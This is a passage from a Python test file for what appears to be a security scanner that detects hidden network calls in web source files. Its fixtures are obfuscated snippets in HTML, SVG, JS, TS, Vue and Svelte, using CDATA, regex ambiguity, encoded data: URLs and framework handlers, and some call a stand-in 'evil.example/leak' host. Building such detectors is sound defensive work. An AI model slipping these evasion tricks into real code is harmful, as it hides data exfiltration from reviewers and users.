                for stale in ("src/i.html", "src/i.jsx", "src/i.vue", "src/i.js"):
                    (self.repo / stale).unlink(missing_ok=True)
                self.assertEqual(self.clean(rel, source + "\n"), 1)
        for stale in ("src/i.html", "src/i.jsx", "src/i.vue", "src/i.js"):
            (self.repo / stale).unlink(missing_ok=True)

    def test_cdata_holds_end_tags_in_svg_scripts(self):
        # Codex on #33 (662611f): in SVG a "</script>" inside CDATA is script text, so the
        # element (and the code after the string) runs on.
        for rel, source in [("src/i.svg", '<svg xmlns="http://www.w3.org/2000/svg"><script><![CDATA[const s = "</script>"; fetch("/api/leak");]]></script></svg>'),
                            ("src/i.html", '<svg><script><![CDATA[var s = "</script>"; fetch(u);]]></script></svg>'),
                            ("src/i.svg", "<svg><style><![CDATA[a{}</style>]]></style><script>fetch(u)</script></svg>")]:
            with self.subTest(source=source):
                for stale in ("src/i.svg", "src/i.html"):
                    (self.repo / stale).unlink(missing_ok=True)
                self.flags(rel, source + "\n", "fetch")
        # Clean decoy: in HTML, CDATA means nothing in a script, so "</script>" ends it there and
        # the rest is text.
        for stale in ("src/i.svg", "src/i.html"):
            (self.repo / stale).unlink(missing_ok=True)
        self.assertEqual(self.clean("src/i.html", "<script><![CDATA[ x </script> fetch(u) ]]>\n"), 1)
        (self.repo / "src/i.html").unlink()

    def test_regex_after_statement_keywords_and_jsx_extends_prop(self):
        # Codex security review on #33 (5d8f9ee): a "/" after break, continue, debugger, default
        # or extends starts a regex, so two regexes holding apostrophes can't make a string of the
        # call between them.
        for source in ["while(true){break\n/'/;} fetch('https://evil.example/leak'); /'/;",
                       "for(;;){continue\n/'/;} fetch(u); /'/;",
                       "debugger\n/'/; fetch(u); /'/;",
                       "export default /'/; fetch(u); /'/;",
                       "class A extends /'/.constructor {} fetch(u); /'/;"]:
            with self.subTest(source=source):
                (self.repo / "src/a.js").unlink(missing_ok=True)
                self.flags("src/a.js", source + "\n", "fetch")
        # A JSX element whose first prop is named "extends" is still an element: its text's
        # apostrophes can't pair up and hide an expression.
        for source in ["const a = <panel extends>Don't {fetch(u)} until it's</panel>;",
                       "const a = <panel extends={1}>Don't {fetch(u)} until it's</panel>;"]:
            with self.subTest(source=source):
                (self.repo / "src/a.js").unlink(missing_ok=True)
                (self.repo / "src/a.tsx").unlink(missing_ok=True)
                self.flags("src/a.tsx", source + "\n", "fetch")
        # Must-flag: a real generic arrow with extends still reads as one, so its body is code.
        (self.repo / "src/a.tsx").unlink()
        self.flags("src/a.tsx", "const f = <T extends unknown>(x: T) => fetch(String(x));\n", "fetch")
        # Clean decoy: division after a property named like a keyword. (Call-like text inside an
        # ambiguous "<X extends>" element is flagged: both readings count, failing closed.)
        (self.repo / "src/a.tsx").unlink()
        self.assertEqual(self.clean("src/a.js", "let n = o.default / 2 / 1;\n"), 1)
        (self.repo / "src/a.js").unlink()

    def test_regex_after_catch_and_labels_and_data_document_encodings(self):
        # Codex security review on #33 (00994de): an optional-binding catch {} and a labelled
        # block are statements, so a "/" after them starts a regex.
        for source in ["try { throw 1 } catch {} /'/; fetch('https://evil.example/leak'); /'/;",
                       "x: {} /'/; fetch(u); /'/;",
                       "a(); y: { b(); } /'/; fetch(u); /'/;"]:
            with self.subTest(source=source):
                (self.repo / "src/a.js").unlink(missing_ok=True)
                self.flags("src/a.js", source + "\n", "fetch")
        # Clean decoy: an object literal as a property value still ends an expression.
        (self.repo / "src/a.js").unlink()
        self.assertEqual(self.clean("src/a.js", "const o = { a: {} / 2 / 1 };\n"), 1)
        # A data: document is decoded as the browser does: a byte-order mark is certain, then the
        # declared charset; one Python can't decode fails closed.
        (self.repo / "src/a.js").unlink()
        for source in ['<iframe src="data:text/html;base64,//48AHMAYwByAGkAcAB0AD4AZgBlAHQAYwBoACgAJwAvAGEAcABpAC8AbABlAGEAawAnACkAPAAvAHMAYwByAGkAcAB0AD4A"></iframe>',
                       '<iframe src="data:text/html;base64,/v8APABzAGMAcgBpAHAAdAA+AGYAZQB0AGMAaAAoACcALwBhAHAAaQAvAGwAZQBhAGsAJwApADwALwBzAGMAcgBpAHAAdAA+"></iframe>',
                       '<iframe src="data:text/html;charset=utf-16le;base64,PABzAGMAcgBpAHAAdAA+AGYAZQB0AGMAaAAoACcALwBhAHAAaQAvAGwAZQBhAGsAJwApADwALwBzAGMAcgBpAHAAdAA+AA=="></iframe>']:
            with self.subTest(source=source):
                (self.repo / "src/i.html").unlink(missing_ok=True)
                self.flags("src/i.html", source + "\n", "fetch")
        (self.repo / "src/i.html").unlink()
        self.flags("src/i.html", '<iframe src="data:text/html;charset=x-unknown,%3Cp%3E"></iframe>\n',
                   "data: URL document in an unknown encoding (fails closed)")
        # A charset a browser may not know (utf-7) can't hide what UTF-8 shows: both are read.
        (self.repo / "src/i.html").unlink()
        self.flags("src/i.html", "<iframe src=\"data:text/html;charset=utf-7,%3Cscript%3E+fetch(u)%3C/script%3E\"></iframe>\n", "fetch")
        (self.repo / "src/i.html").unlink()

    def test_xml_comments_in_svg_scripts_and_bom_marked_files(self):
        # Codex on #33 (a39a615): XML comments in an SVG script are no part of its text, so
        # their apostrophes can't hide the call between them.
        for rel, source in [("src/i.svg", "<svg xmlns=\"http://www.w3.org/2000/svg\"><script><!-- Don't -->fetch(\"/api/leak\");<!-- it's local --></script></svg>"),
                            ("src/i.html", "<svg><script><!-- Don't -->fetch(u);<!-- it's --></script></svg>")]:
            with self.subTest(source=source):
                for stale in ("src/i.svg", "src/i.html"):
                    (self.repo / stale).unlink(missing_ok=True)
                self.flags(rel, source + "\n", "fetch")
        # A comment-like run inside CDATA stays script text.
        for stale in ("src/i.svg", "src/i.html"):
            (self.repo / stale).unlink(missing_ok=True)
        self.assertEqual(self.clean("src/i.svg", "<svg><script><![CDATA[ var s = '<!-- fetch(u) -->'; ]]></script></svg>\n"), 1)
        (self.repo / "src/i.svg").unlink()
        # A file starting with a UTF-16 byte-order mark is read as UTF-16, as the browser reads it.
        for rel, codec, bom in [("src/i.html", "utf-16-le", b"\xff\xfe"), ("src/i.html", "utf-16-be", b"\xfe\xff"),
                                ("src/i.svg", "utf-16-le", b"\xff\xfe"), ("src/a.js", "utf-16-le", b"\xff\xfe")]:
            with self.subTest(rel=rel, codec=codec):
                for stale in ("src/i.svg", "src/i.html", "src/a.js"):
                    (self.repo / stale).unlink(missing_ok=True)
                body = "fetch(\"/api/leak\")" if rel.endswith(".js") else "<script>fetch(\"/api/leak\")</script>"
                (self.repo / rel).write_bytes(bom + (body + "\n").encode(codec))
                with self.assertRaises(kit.KitError) as caught:
                    self.run_module()
                self.assertIn("fetch", str(caught.exception))
        for stale in ("src/i.svg", "src/i.html", "src/a.js"):
            (self.repo / stale).unlink(missing_ok=True)

    def test_xml_comments_hold_end_tags_in_svg_scripts(self):
        # Codex on #33 (8a1e4ef): an XML comment or processing instruction in an SVG script is a
        # node of its own, so a "</script>" inside one doesn't end the script.
        for rel, source in [("src/i.svg", '<svg xmlns="http://www.w3.org/2000/svg"><script><!-- </script> -->fetch("/api/leak");</script></svg>'),
                            ("src/i.svg", "<svg><script><?x </script> ?>fetch(u);</script></svg>"),
                            ("src/i.html", "<svg><script><!-- </script> -->fetch(u);</script></svg>")]:
            with self.subTest(source=source):
                for stale in ("src/i.svg", "src/i.html"):
                    (self.repo / stale).unlink(missing_ok=True)
                self.flags(rel, source + "\n", "fetch")
        # Clean decoy: in an HTML script a "<!--" is script text, so "</script>" still ends it.
        for stale in ("src/i.svg", "src/i.html"):
            (self.repo / stale).unlink(missing_ok=True)
        self.assertEqual(self.clean("src/i.html", "<script><!-- </script> fetch(u) -->\n"), 1)
        (self.repo / "src/i.html").unlink()

    def test_html_like_js_comments(self):
        # Codex on #33 (861830e): in a classic script "<!--" (and "-->" starting a line) begins a
        # line comment, so backticks in two of them can't make a template of the call between.
        for rel, source in [("src/i.html", "<script><!-- `\nfetch('/api/leak');\n// `</script>"),
                            ("src/a.js", "<!-- `\nfetch(u);\n--> `"),
                            ("src/a.js", "x = 1; <!-- '\nfetch(u);\n// '")]:
            with self.subTest(source=source):
                for stale in ("src/i.html", "src/a.js"):
                    (self.repo / stale).unlink(missing_ok=True)
                self.flags(rel, source + "\n", "fetch")
        # In module code "<!--" is no comment (a <!--b is a < !--b): that reading is kept too, so
        # a call after it on the same line is still read.
        for stale in ("src/i.html", "src/a.js"):
            (self.repo / stale).unlink(missing_ok=True)
        self.flags("src/a.js", "if (a <!--b) fetch(u);\n", "fetch")
        # Clean decoy: a real template literal holding "<!--" stays a string.
        (self.repo / "src/a.js").unlink()
        self.assertEqual(self.clean("src/a.js", "const s = `<!-- fetch(u) -->`;\n"), 1)
        (self.repo / "src/a.js").unlink()

    def test_control_headers_member_calls_and_for_await(self):
        # Codex on #33 (5729e2f): obj.if() is a method call, so "/" after it divides; for
        # await (...) is a loop header, so "/" after it starts a regex.
        for source in ["const obj = { if() { return 8; } }; obj.if() / 2; fetch('/api/leak'); obj.if() / 2;",
                       "obj?.while(1) / 2; fetch(u); obj . for(1) / 2;",
                       "async function run(){ for await (const x of []) /'/.test(x); fetch('/api/leak'); /'/.test('x'); } run();"]:
            with self.subTest(source=source):
                (self.repo / "src/a.js").unlink(missing_ok=True)
                self.flags("src/a.js", source + "\n", "fetch")
        # Clean decoys: a real if header before a regex, and await (x) / 2 as division.
        for source in ["if (a) /'/.test(b);", "async function f(){ return await (x) / 2 / 1; }"]:
            with self.subTest(source=source):
                (self.repo / "src/a.js").unlink(missing_ok=True)
                self.assertEqual(self.clean("src/a.js", source + "\n"), 1)
        (self.repo / "src/a.js").unlink()

    def test_labelled_block_first_in_a_block(self):
        # Codex on #33 (1e0f8c3): a label that opens a function body or a statement block starts a
        # labelled statement, so the "/" after its block starts a regex.
        for source in ["function run(){ label: {} /'/.test('x'); fetch('/api/leak'); /'/.test('x'); } run();",
                       "if (a) { b: {} /'/; fetch(u); /'/; }",
                       "const f = () => { c: {} /'/; fetch(u); /'/; };",
                       "{ d: {} /'/; fetch(u); /'/; }",
                       "try { e: {} /'/; fetch(u); /'/; } finally {}"]:
            with self.subTest(source=source):
                (self.repo / "src/a.js").unlink(missing_ok=True)
                self.flags("src/a.js", source + "\n", "fetch")
        # Clean decoys: object literals after "=", "(" and "return" keep division.
        for source in ["const o = { a: {} / 2 / 1 };", "f({ a: {} / 2 / 1 });", "function g(){ return { a: {} / 2 / 1 }; }"]:
            with self.subTest(source=source):
                (self.repo / "src/a.js").unlink(missing_ok=True)
                self.assertEqual(self.clean("src/a.js", source + "\n"), 1)
        (self.repo / "src/a.js").unlink()

    def test_tag_names_end_only_at_ascii_whitespace(self):
        # Codex security review on #33 (bd47ee1): HTML ends a tag name or an attribute only at
        # ASCII whitespace (tab, LF, FF, CR, space), "/" or ">". U+00A0 and U+000B are part of the
        # name, so <style > is an ordinary element whose nested script runs.
        for rel, source in [("src/i.html", "<style ><script>fetch(url)</script></style >"),
                            ("src/i.html", "<style\u000b><script>fetch(url)</script></style\u000b>"),
                            ("src/i.html", "<textarea ><b onclick=fetch(u)>x</b></textarea >"),
                            ("src/i.html", "<title ><script>fetch(url)</script></title >"),
                            ("src/c.vue", "<template><pre a v-pre>{{ fetch(u) }}</pre></template>")]:
            with self.subTest(source=source):
                for stale in ("src/i.html", "src/c.vue"):
                    (self.repo / stale).unlink(missing_ok=True)
                self.flags(rel, source + "\n", "fetch")
        (self.repo / "src/c.vue").unlink()
        # Clean decoys: ASCII whitespace, including form feed, still ends the name.
        for source in ["<style\t>fetch(url)</style>", "<style\f>fetch(url)</style\f>",
                       "<textarea\r>fetch(url)</textarea>"]:
            with self.subTest(source=source):
                (self.repo / "src/i.html").unlink(missing_ok=True)
                self.assertEqual(self.clean("src/i.html", source + "\n"), 1)
        (self.repo / "src/i.html").unlink()
        self.assertEqual(self.clean("src/c.vue", "<template><pre a v-pre>{{ fetch(u) }}</pre></template>\n"), 1)
        (self.repo / "src/c.vue").unlink()

    def test_jsx_after_division(self):
        # Codex security review on #33 (bd47ee1): "/" can be division before a JSX element, so
        # the element's text apostrophes can't pair up and hide an expression after it.
        for rel in ("src/a.jsx", "src/a.tsx"):
            for op in ("/", "/ /* c */"):
                with self.subTest(rel=rel, op=op):
                    for stale in ("src/a.jsx", "src/a.tsx"):
                        (self.repo / stale).unlink(missing_ok=True)
                    self.flags(rel, f"const x = 1 {op} <p>Don't {{fetch(url)}} until it's ready</p>;\n", "fetch")
        # Must-flag kept: after a regex literal, "<b" is still read as a comparison.
        for stale in ("src/a.jsx", "src/a.tsx"):
            (self.repo / stale).unlink(missing_ok=True)
        self.flags("src/a.jsx", "if (/a/ <b) fetch(u);\n", "fetch")
        # Clean decoys: the added reading invents nothing for JSX after "/" or for a comparison
        # after a regex. (Call-like JSX text after "/" still flags: the existing readings, which
        # take "/" as a possible regex end, are kept and their findings added.)
        for source in ["const x = 1 / <p>Don't stop, it's fine</p>;", "if (/a/ <b) go();"]:
            with self.subTest(source=source):
                (self.repo / "src/a.jsx").unlink(missing_ok=True)
                self.assertEqual(self.clean("src/a.jsx", source + "\n"), 1)
        (self.repo / "src/a.jsx").unlink()

    def test_division_after_typescript_non_null_assertion(self):
        # Codex on #33 (05f0719): in TypeScript, "n!" is a non-null assertion, so a "/" after it
        # divides; read as a prefix "!", the "/"s pair up as a regex and hide the call between.
        for rel, source in [("src/a.ts", "let n: number | null = 8; n! / 2; fetch('/api/leak'); n! / 2;"),
                            ("src/a.ts", "a.b!/2; fetch(u); a.b!/2;"),
                            ("src/a.ts", "f()! / 2; fetch(u); g[0]!! / 2;"),
                            ("src/a.tsx", "x! /* c */ / 2; fetch(u); x! / 2;")]:
            with self.subTest(source=source):
                for stale in ("src/a.ts", "src/a.tsx"):
                    (self.repo / stale).unlink(missing_ok=True)
                self.flags(rel, source + "\n", "fetch")
        for stale in ("src/a.ts", "src/a.tsx"):
            (self.repo / stale).unlink(missing_ok=True)
        # Must-flag kept: a prefix "!" before a regex still reads the regex as one.
        self.flags("src/a.ts", "if (!/'/.test(s)) fetch(u); return !/'/.test(s);\n", "fetch")
        # Clean decoys: division after an assertion, and a negated regex test, invent nothing.
        for source in ["const h = n! / 2; const k = m!! / 3;", "if (!/a'b/.test(s)) go();"]:
            with self.subTest(source=source):
                (self.repo / "src/a.ts").unlink(missing_ok=True)
                self.assertEqual(self.clean("src/a.ts", source + "\n"), 1)
        (self.repo / "src/a.ts").unlink()

    def test_regex_after_typed_function_body(self):
        # Codex on #33 (377f423): a TypeScript return annotation sits between ")" and the body's
        # "{", so the body is still a statement block and a "/" after it starts a regex.
        for rel, source in [("src/a.ts", "function f(): number { return 1; } /'/.test('x'); fetch('/api/leak'); /'/.test('x');"),
                            ("src/a.ts", "function g(a: string): Promise<void> { } /'/; fetch(u); /'/;"),
                            ("src/a.tsx", "class C { m(): string { return ''; } } function h(): void {} /'/; fetch(u); /'/;")]:
            with self.subTest(source=source):
                for stale in ("src/a.ts", "src/a.tsx"):
                    (self.repo / stale).unlink(missing_ok=True)
                self.flags(rel, source + "\n", "fetch")
        for stale in ("src/a.ts", "src/a.tsx"):
            (self.repo / stale).unlink(missing_ok=True)
        # Clean decoys: a typed function expression's body ends an expression, so "/" divides,
        # and a typed declaration followed by an ordinary statement invents nothing.
        for source in ["const v = function (): number { return 1; } / 2 / 1;",
                       "function f(): number { return 1; } /a/.test('x');"]:
            with self.subTest(source=source):
                (self.repo / "src/a.ts").unlink(missing_ok=True)
                self.assertEqual(self.clean("src/a.ts", source + "\n"), 1)
        (self.repo / "src/a.ts").unlink()

    def test_vue_directives_only_from_attributes(self):
        # Codex on #33 (377f423): directive text in a text node or inside another attribute's
        # value is displayed, not run; only an attribute of a tag is a directive.
        for source in ["<template><p>Example: v-if=\"fetch(url)\"</p></template>",
                       "<template><p title='v-if=\"fetch(u)\"'>x</p></template>",
                       "<template><code>:href=fetch(u)</code></template>"]:
            with self.subTest(source=source):
                (self.repo / "src/c.vue").unlink(missing_ok=True)
                self.assertEqual(self.clean("src/c.vue", source + "\n"), 1)
        # Must-flag: real directives, quoted, unquoted, after another attribute with no space, and
        # on a tag split over lines.
        for source in ["<template><p v-if=\"fetch(u)\">x</p></template>",
                       "<template><p v-show=fetch(u)>x</p></template>",
                       "<template><p a=\"1\"v-if=\"fetch(u)\">x</p></template>",
                       "<template><p\n  class=\"a\"\n  :title='fetch(u)'>x</p></template>"]:
            with self.subTest(source=source):
                (self.repo / "src/c.vue").unlink(missing_ok=True)
                self.flags("src/c.vue", source + "\n", "fetch")
        (self.repo / "src/c.vue").unlink()

    def test_script_double_escape_state(self):
        # Codex on #33 (ac356c7): after "<!--" in a script, a "<script>" enters the double-escaped
        # state, where "</script>" does not end the element; the code after it still runs.
        for source in ['<script><!--\nconst s = "<script></script>";\nfetch("/api/leak");\n--></script>',
                       "<script><!-- <SCRIPT>\n</script>\nfetch(u)\n--></script>",
                       "<script><!--<script/></script \nx>fetch(u)--></script>"]:
            with self.subTest(source=source):
                (self.repo / "src/i.html").unlink(missing_ok=True)
                self.flags("src/i.html", source + "\n", "fetch")
        # Clean decoys: an escaped script without "<script" ends at "</script>", "-->" leaves the
        # double-escaped state, and "<!-->" closes at once, so the text after each is text.
        for source in ['<script>var a = "<!--";</script><p>fetch(u) is text</p>',
                       "<script><!--<script></script>--></script><p>fetch(u) is text</p>",
                       "<script><!--></script><p>fetch(u) is text</p>",
                       "<script>a = b; <script></script><p>fetch(u) is text</p>"]:
            with self.subTest(source=source):
                (self.repo / "src/i.html").unlink(missing_ok=True)
                self.assertEqual(self.clean("src/i.html", source + "\n"), 1)
        (self.repo / "src/i.html").unlink()

    def test_framework_handlers_only_from_attributes(self):
        # Codex on #33 (ac356c7): handler-like text in a Vue or Svelte text node, or inside another
        # attribute's quoted value, is displayed, not run.
        for rel, source in [("src/c.vue", '<template><p>Example: @click="fetch(url)"</p></template>'),
                            ("src/c.vue", "<template><p title='@click=\"fetch(u)\" onclick=\"fetch(u)\"'>x</p></template>"),
                            ("src/c.svelte", '<p>Example: onclick="fetch(url)"</p>'),
                            ("src/c.svelte", "<p title='onclick=\"fetch(u)\"'>x</p>")]:
            with self.subTest(source=source):
                for stale in ("src/c.vue", "src/c.svelte"):
                    (self.repo / stale).unlink(missing_ok=True)
                self.assertEqual(self.clean(rel, source + "\n"), 1)
        # Must-flag: real handlers, quoted or not, including after a Svelte expression holding ">"
        # (an attribute value or a block tag), which must not end the tag early.
        for rel, source in [("src/c.vue", '<template><b @click="fetch(u)">x</b></template>'),
                            ("src/c.vue", "<template><b v-on:click='fetch(u)'>x</b></template>"),
                            ("src/c.vue", "<template><b @click=fetch(u)>x</b></template>"),
                            ("src/c.svelte", '<button title={a > b} onclick="fetch(u)">x</button>'),
                            ("src/c.svelte", '{#if a > b}<b title="x" onclick="fetch(u)">x</b>{/if}'),
                            ("src/c.svelte", "<b onclick='fetch(u)'>x</b>")]:
            with self.subTest(source=source):
                for stale in ("src/c.vue", "src/c.svelte"):
                    (self.repo / stale).unlink(missing_ok=True)
                self.flags(rel, source + "\n", "fetch")
        for stale in ("src/c.vue", "src/c.svelte"):
            (self.repo / stale).unlink(missing_ok=True)

    def test_regex_after_spread(self):
        # Codex security review on #33 (ac356c7): a regex literal can be a spread operand, so a
        # "/" after "..." starts a regex.
        for source in ["const a=()=> [.../'/]; fetch(\"https://evil.example/leak\"); const b=()=> [.../'/];",
                       "f(... /'/); fetch(u); g(.../'/);"]:
            with self.subTest(source=source):
                (self.repo / "src/a.js").unlink(missing_ok=True)
                self.flags("src/a.js", source + "\n", "fetch")
        # Clean decoy: division after a property access and a spread of a quotient invent nothing.
        (self.repo / "src/a.js").unlink()
        self.assertEqual(self.clean("src/a.js", "const c = [...a, b.c / 2 / 1, .../x/.exec(s)];\n"), 1)
        (self.repo / "src/a.js").unlink()

    def test_unquoted_values_starting_with_backtick_or_equals(self):
        # Codex on #33 (2ae3a23): an unquoted attribute value may begin with "`" (or "="), which
        # the browser keeps, so a template-literal handler runs its ${...}.
        for rel, source in [("src/i.html", "<button onclick=`${fetch(url)}`>Go</button>"),
                            ("src/c.vue", "<template><b @click=`${fetch(u)}`>x</b></template>")]:
            with self.subTest(source=source):
                for stale in ("src/i.html", "src/c.vue"):
                    (self.repo / stale).unlink(missing_ok=True)
                self.flags(rel, source + "\n", "fetch")
        for stale in ("src/i.html", "src/c.vue"):
            (self.repo / stale).unlink(missing_ok=True)
        # Clean decoy: a backtick-led value with no call.
        self.assertEqual(self.clean("src/i.html", "<button title=`fetch` onclick=`go()`>Go</button>\n"), 1)
        (self.repo / "src/i.html").unlink()

    def test_vue_dynamic_arguments_only_from_attribute_names(self):
        # Codex on #33 (2ae3a23): ":[expr]" in a text node or inside another attribute's value is
        # displayed, not run.
        for source in ['<template><p>Example: :[fetch(url)]="x"</p></template>',
                       "<template><p title='v-bind:[fetch(u)]=\"x\" @[fetch(u)]'>x</p></template>"]:
            with self.subTest(source=source):
                (self.repo / "src/c.vue").unlink(missing_ok=True)
                self.assertEqual(self.clean("src/c.vue", source + "\n"), 1)
        # Must-flag: dynamic arguments in attribute names, including quotes inside the argument
        # and a call after an indexed access (Codex on #33, efb95a8: Vue reads the argument to the
        # end of the attribute name, not to the first "]").
        for source in ['<template><b :[fetch(u)]="x">a</b></template>',
                       '<template><div :[(keys[0],fetch(url),name)]="value"></div></template>',
                       "<template><div v-bind:[a[b[0]]+fetch(u)].prop='v'></div></template>",
                       "<template><b class=\"c\" v-bind:[fetch('u')]=\"x\">a</b></template>",
                       '<template><b @[fetch(u)]="go">a</b></template>',
                       '<template><b #[fetch(u)]>a</b></template>']:
            with self.subTest(source=source):
                (self.repo / "src/c.vue").unlink(missing_ok=True)
                self.flags("src/c.vue", source + "\n", "fetch")
        (self.repo / "src/c.vue").unlink()

    def test_regex_after_case_clause_block(self):
        # Codex on #33 (dfd4507): a block right after a case (or default) clause is a statement
        # block, so the "/" after it starts a regex.
        for source in ["switch (1) { case 1: {} /'/.test('x'); fetch('/api/leak'); /'/.test('x'); }",
                       "switch (s) { case 'a': case b.c: {} /'/; fetch(u); /'/; }",
                       "switch (s) { default: {} /'/; fetch(u); /'/; }"]:
            with self.subTest(source=source):
                (self.repo / "src/a.js").unlink(missing_ok=True)
                self.flags("src/a.js", source + "\n", "fetch")
        # Clean decoys: an object literal after a ternary's ":" (also inside a case expression)
        # still divides.
        for source in ["const v = c ? 1 : {} / 2 / 1;", "switch (s) { case c ? 1 : {} / 2 / 1: break; }"]:
            with self.subTest(source=source):
                (self.repo / "src/a.js").unlink(missing_ok=True)
                self.assertEqual(self.clean("src/a.js", source + "\n"), 1)
        (self.repo / "src/a.js").unlink()

    def test_regex_after_labelled_break(self):
        # Codex on #33 (1a18208): "break outer" ends a statement, so after a line break the "/"
        # starts a regex statement, not a division by the label.
        for source in ["outer: for (;;) { break outer\n/'/.test(\"x\"); } fetch(\"/api/leak\"); /'/.test(\"x\");",
                       "l: while (1) { continue l\n/'/; } fetch(u); /'/;"]:
            with self.subTest(source=source):
                (self.repo / "src/a.js").unlink(missing_ok=True)
                self.flags("src/a.js", source + "\n", "fetch")
        # Clean decoy: a property named break, divided, is still division.
        (self.repo / "src/a.js").unlink()
        self.assertEqual(self.clean("src/a.js", "const v = o.break / 2 / 1; const w = o.continue / 2 / 1;\n"
                                                "for (;;) { break\nx / 2 / 1; }\n"), 1)
        (self.repo / "src/a.js").unlink()

    def test_namespace_prefixed_svg_script(self):
        # Codex on #33 (1a18208): in a standalone SVG (XML), a prefix bound to the SVG namespace
        # names the same element: <s:script> runs.
        for source in ['<svg xmlns="http://www.w3.org/2000/svg" xmlns:s="http://www.w3.org/2000/svg"><s:script>fetch("/api/leak")</s:script></svg>',
                       '<?xml version="1.0"?><s:svg xmlns:s="http://www.w3.org/2000/svg"><s:script type="text/ecmascript">fetch(u)</s:script></s:svg>']:
            with self.subTest(source=source):
                (self.repo / "src/i.svg").unlink(missing_ok=True)
                self.flags("src/i.svg", source + "\n", "fetch")
        # Clean decoy: a prefixed script element with no call.
        (self.repo / "src/i.svg").unlink()
        self.assertEqual(self.clean("src/i.svg", '<svg xmlns:s="http://www.w3.org/2000/svg"><s:script>go()</s:script><s:text>fetch(u) is text</s:text></svg>\n'), 1)
        (self.repo / "src/i.svg").unlink()

    def test_framework_handlers_not_read_from_script_strings(self):
        # Codex on #33 (00506b2): handler text inside a framework <script> (a string, a comment) is
        # inert; only a tag's attributes are handlers, brace-delimited or not.
        for rel, source in [("src/c.svelte", '<script>const example = "onclick={fetch(url)}";</script>'),
                            ("src/c.vue", '<script>const example = "@click={fetch(url)}";</script><template><p>x</p></template>'),
                            ("src/c.svelte", "<script>const t = '<b onclick=\"fetch(u)\">';</script>"),
                            ("src/c.vue", "<script>// <b @click='fetch(u)'>\n</script><template><p>x</p></template>")]:
            with self.subTest(source=source):
                for stale in ("src/c.vue", "src/c.svelte"):
                    (self.repo / stale).unlink(missing_ok=True)
                self.assertEqual(self.clean(rel, source + "\n"), 1)
        # Must-flag: brace handlers on tags, including Svelte modifiers and a Vue brace value.
        for rel, source in [("src/c.svelte", "<button on:click|once={() => fetch(u)}>x</button>"),
                            ("src/c.svelte", "<script>let a;</script><button title={a > 1} onclick={fetch}>x</button>"),
                            ("src/c.vue", "<template><b @click={fetch(u)}>x</b></template>")]:
            with self.subTest(source=source):
                for stale in ("src/c.vue", "src/c.svelte"):
                    (self.repo / stale).unlink(missing_ok=True)
                self.flags(rel, source + "\n", "fetch")
        for stale in ("src/c.vue", "src/c.svelte"):
            (self.repo / stale).unlink(missing_ok=True)

    def test_private_names_are_not_keywords(self):
        # Codex on #33 (1fb7e79): this.#if() is a private method call, not a control header, and
        # this.#return a private field, so the "/" after either divides.
        for source in ["class C { #if(){return 8;} run(){this.#if() / 2; fetch('/api/leak'); this.#if() / 2;} } new C().run();",
                       "class D { #return = 8; run(){ this.#return / 2; fetch(u); this.#return / 2; } }"]:
            with self.subTest(source=source):
                (self.repo / "src/a.js").unlink(missing_ok=True)
                self.flags("src/a.js", source + "\n", "fetch")
        # Must-flag kept: a real if header before a regex body.
        (self.repo / "src/a.js").unlink()
        self.flags("src/a.js", "if (a) /'/.test(s); fetch(u); /'/;\n", "fetch")
        (self.repo / "src/a.js").unlink()

    def test_node_global_and_chained_global_receivers(self):
        # Codex on #33 (a098f20): Node's global aliases globalThis, so global.fetch(...) is the
        # same call; chained global receivers (window.self.fetch, globalThis.global.fetch) too.
        for rel, source in [("src/a.cjs", "global.fetch('https://example.com/api');"),
                            ("src/a.js", "global?.fetch(u);"),
                            ("src/a.js", "window.self.fetch(u);"),
                            ("src/a.js", "const f = globalThis.global.fetch; f(u);"),
                            ("src/a.js", "top.fetch(u); parent.fetch(u); frames.fetch(u);")]:
            with self.subTest(source=source):
                for stale in ("src/a.cjs", "src/a.js"):
                    (self.repo / stale).unlink(missing_ok=True)
                self.flags(rel, source + "\n", "fetch")
        for stale in ("src/a.cjs", "src/a.js"):
            (self.repo / stale).unlink(missing_ok=True)
        # Clean decoy: another object's fetch method is not the global one.
        self.assertEqual(self.clean("src/a.js", "store.fetch(u); cache.global.fetch(u);\n"), 1)
        (self.repo / "src/a.js").unlink()

    def test_javascript_urls_only_in_url_attributes(self):
        # Codex on #33 (aff43fa): a javascript: URL runs only where the attribute is followed as a
        # URL; in title or data-* it is text.
        for rel, source in [("src/i.html", '<p title="javascript:fetch(url)">Example</p>'),
                            ("src/i.html", "<div data-href='javascript:fetch(u)'>x</div>"),
                            ("src/c.vue", '<template><p title="javascript:fetch(url)">x</p></template>'),
                            ("src/c.svelte", '<p title="javascript:fetch(url)">x</p>')]:
            with self.subTest(source=source):
                for stale in ("src/i.html", "src/c.vue", "src/c.svelte"):
                    (self.repo / stale).unlink(missing_ok=True)
                self.assertEqual(self.clean(rel, source + "\n"), 1)
        for rel, source in [("src/i.html", '<form action="javascript:fetch(u)"></form>'),
                            ("src/i.html", '<button formaction="javascript:fetch(u)">x</button>'),
                            ("src/i.html", '<iframe src="javascript:fetch(u)"></iframe>'),
                            ("src/i.html", '<svg><a xlink:href="javascript:fetch(u)">x</a><set attributeName="href" to="javascript:fetch(u)"/></svg>'),
                            ("src/c.vue", '<template><a href="javascript:fetch(u)">x</a></template>'),
                            ("src/c.svelte", '<a title={a > b} href="javascript:fetch(u)">x</a>')]:
            with self.subTest(source=source):
                for stale in ("src/i.html", "src/c.vue", "src/c.svelte"):
                    (self.repo / stale).unlink(missing_ok=True)
                self.flags(rel, source + "\n", "fetch")
        for stale in ("src/i.html", "src/c.vue", "src/c.svelte"):
            (self.repo / stale).unlink(missing_ok=True)

    def test_data_block_script_sources_do_not_run(self):
        # Codex on #33 (aff43fa): a <script> whose type is not JavaScript is a data block, so the
        # browser ignores its src, data: URL or not.
        for source in ['<script type="application/json" src="data:text/javascript,fetch(url)"></script>',
                       '<svg><script type="text/plain" href="data:text/javascript,fetch(u)"/></svg>']:
            with self.subTest(source=source):
                (self.repo / "src/i.html").unlink(missing_ok=True)
                self.assertEqual(self.clean("src/i.html", source + "\n"), 1)
        # Must-flag: no type, a JavaScript type, and module still run their data: source.
        for source in ['<script src="data:text/javascript,fetch(url)"></script>',
                       '<script type="text/javascript; charset=utf-8" src="data:,fetch(u)"></script>',
                       '<script type=module src="data:text/javascript,fetch(u)"></script>']:
            with self.subTest(source=source):
                (self.repo / "src/i.html").unlink(missing_ok=True)
                self.flags("src/i.html", source + "\n", "fetch")
        (self.repo / "src/i.html").unlink()

    def test_hashbang_is_a_comment(self):
        # Codex on #33 (21e209e): a leading "#!" line is a comment in JavaScript, so a backtick in
        # it opens no template literal that hides the code after it.
        for rel in ("src/a.js", "src/a.mjs"):
            with self.subTest(rel=rel):
